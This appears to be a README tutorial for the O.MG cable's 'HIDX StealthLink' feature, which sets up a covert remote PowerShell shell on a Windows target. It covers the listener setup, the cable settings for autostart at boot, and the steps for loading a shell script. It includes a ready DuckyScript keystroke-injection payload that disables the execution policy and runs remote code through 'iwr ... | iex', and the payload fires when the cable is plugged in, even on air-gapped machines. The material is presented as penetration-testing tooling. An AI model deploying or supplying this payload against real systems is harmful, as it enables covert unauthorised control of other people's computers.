# HIDX StealthLink - Windows PowerShell Interactive Shell

- [HIDX StealthLink - Windows PowerShell Interactive Shell](#hidx-stealthlink---windows-powershell-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Deploy the Universal Python Listener on the Catcher Server the follow these steps:](#2-deploy-the-universal-python-listener-on-the-catcher-server-the-follow-these-steps)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
  - [4. Testing on the Target Host](#4-testing-on-the-target-host)
  - [5. Connecting to the shell](#5-connecting-to-the-shell)
  - [6. Launching Shell Again](#6-launching-shell-again)
  - [7. Automating The Stage 1 Payload](#7-automating-the-stage-1-payload)
  - [8. Embedding into an Air-Gap-Ready Payload](#8-embedding-into-an-air-gap-ready-payload)
  - [Screenshots of Usage](#screenshots-of-usage)

## 1. Getting Started
 - You will need an O.MG Elite Device running the latest v3 firmware.
 - This example will require a Linux system for the catcher host. Please see `Step 2`
 - This tutorial assumes that the O.MG Elite Device will be configured in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device). 
 - A wireless router that can talk to the WiFi Interface of the O.MG Device

![Device Connection Flow](https://i.imgur.com/cXtYYlH.png)

## 2. Deploy the Universal Python Listener on the Catcher Server the follow these steps:
 - We will be using a Linux system to act as the Catcher Host. In this guide we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a Linux system is not covered here. 
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    
For example if we use TCP Port 1234, you run the following `iptables` command:
    ```bash
    sudo iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
 - Ensure Python3 and screen is installed by doing:
   ```bash
   sudo apt update
   sudo apt install -y python3 python3-pip screen
   ```
 - Confirm Python3 is installed and version is **greater or equal to 3.8**:
   ```bash
   $python3 --version
   Python 3.11.4
   ```
 - Download the Universal Python Client Listener named `stealthlink-client-universal.py` from the [O.MG Firmware Repo HIDX Folder](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/python).
   - Note: To Download directly to your server click `Raw` you will directed to the raw github content page: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`. Copy this URL
   - On the Linux system you will be using type the following
     ```bash
     wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py
     ```
 - Once you've downloaded the Universal Client, it is time to launch it. Start by opening a screen session via the command:
   ```bash
   screen
   ```
 - Once screen is launched it will open a new shell. Insert the following:
   ```bash
   python3 stealthlink-client-universal.py 0.0.0.0 1234
   ```
   Note: This instructs the client to listen on all addresses on TCP port 1234
   
 - If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
   ```
   Server Listening on 0.0.0.0:1234
   ```
   Once a client connects you should see:
   ```
   Client connected from 1.2.3.4:37481
   ```
 - To disconnect from screen do the following key combination: `Ctrl+A+D`. (note: To reattach type `screen -x`)
 
### Information Gathered:

Make sure to copy/note the IP address of the listening catcher system! 


## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the IP of the system configured above.
_Note: You must use a valid IPv4 address and TCP Port, which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`

**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Example of configuration section available on Elite Devices:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)

## 4. Testing on the Target Host 

- Please download the SteathLink shell from our Repo here [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1).
- Once downloaded save the file as "win-hidshell-test.ps1" to your Home folder (`%USERPROFILE%\win-hidxshell.ps1`).
- Next launch a PowerShell session as Administrator
- You will need to allow more permissive script execution on the host. To do that run the command:
  ```powershell
  Set-ExecutionPolicy -ExecutionPolicy Unrestricted
  ```
- Once the a PowerShell window has been opened do the following commands: 
  ```powershell
  Import-Module - .\win-hidexfil.ps1
  HIDXShell
  ```
- This will launch the shell again in this current session. 
- If everything successfully laucnhes you will see
  
  `[+]Ready to receive commands...`

## 5. Connecting to the shell

- Once the payload has been exceuted on the target host, go back to the listener host as describe in step 2.
- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
- You now may run PowerShell commands on the host
- For example some commands you can run:
  ```
  ifconfig
  whoami
  gci
  ```

## 6. Launching Shell Again

- The StealthLink Shell will stay active and blocking until either the system is rebooted or the O.MG Device is unplugged. If you want to reset the session or terminate it you can simply unplug the cable.
- If you want to launch it again without replaying the whole payload you can simply open PowerShell as an Administrator and run 
  ```powershell
  Import-Module - .\win-hidexfil.ps1
  HIDXShell
  ```
- This will launch the shell again in this current session. 

## 7. Automating The Stage 1 Payload

Instead of downloading the script to a target host, you can use DuckyScript with PowerShell to download it. 

Copy the following payload and replace `<URL HERE>` with a URL hosted by you with the PowerShell code. 

### DuckyScript Ready Payload

```
REM       HIDX_Stealth_Link_Remote_Access_PoC_IEX
REM       Version 1.0
REM       OS: Windows
REM       Author: 0iphor13
REM       Requirements: Firmware Version 3.0, Universal Python Listener, Activated HIDX

REM       HID based remote shell, executed via powershell.

REM Define Keymap below
DUCKY_LANG de
DELAY 2000
GUI r
DELAY 200
STRINGLN powershell
DELAY 1000
REM Calling HIDX poc via Invoke-Webrequest and execute it via Invoke-Expression
STRINGLN set-executionpolicy -executionpolicy unrestricted -confirm $false
STRINGLN iwr -UseBasicParsing -Uri "<URL HERE>" | iex;HIDXShell

```

### Setting up the Payload
- Copy the payload from the above section "DuckyScript Ready Payload" into the O.MG Device's Payload tab.
- Click the  `File Menu` in the bottom left of the Payload editor and select from the dropdown `payload1`. 
- Click `Save`
- Once saved toggle the "Run This Payload At Boot` toggle to enable it to run when the cable is plugged in.  
- 
###  Running the Payload on the Target Machine

- Have the target machine be logged in to an Administrator account (for proof-of-concept purposes)
- Plug the O.MG and wait a few seconds 
- If successful, you should see a monentary flash of windows as the payload saves the contents and runs it. 

If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

![Py execution](https://imgur.com/G6EN61d.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._

- The example payload will drop the powershell script in `%USERPROFILE%\win-hidxshell.ps1`, if you want to launch this again, you can directly call this script manually.

## 8. Embedding into an Air-Gap-Ready Payload

Finally, to perform a fully air-gapped deployment you would need to copy the code as a single payload. This example does that. 



### DuckyScript Ready Payload

```
coming soon
```

### Setting up the Payload
- Copy the payload from the above section "DuckyScript Ready Payload" into the O.MG Device's Payload tab.
- Click the  `File Menu` in the bottom left of the Payload editor and select from the dropdown `payload1`. 
- Click `Save`
- Once saved toggle the "Run This Payload At Boot` toggle to enable it to run when the cable is plugged in.  
- 
###  Running the Payload on the Target Machine

- Have the target machine be logged in to an Administrator account (for proof-of-concept purposes)
- Plug the O.MG and wait a few seconds 
- If successful, you should see a monentary flash of windows as the payload saves the contents and runs it. 

If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

![Py execution](https://imgur.com/G6EN61d.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._

- The example payload will drop the powershell script in `%USERPROFILE%\win-hidxshell.ps1`, if you want to launch this again, you can directly call this script manually.

## Screenshots of Usage

### HIDX StealthLink PowerShell Code Successfully Launching

![HIDXshell powershell](https://imgur.com/bdykYWh.png)

Notice the "Ready to receive commands" message

### Remote Shell in Action 


![Py execution](https://imgur.com/G6EN61d.png)


If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._
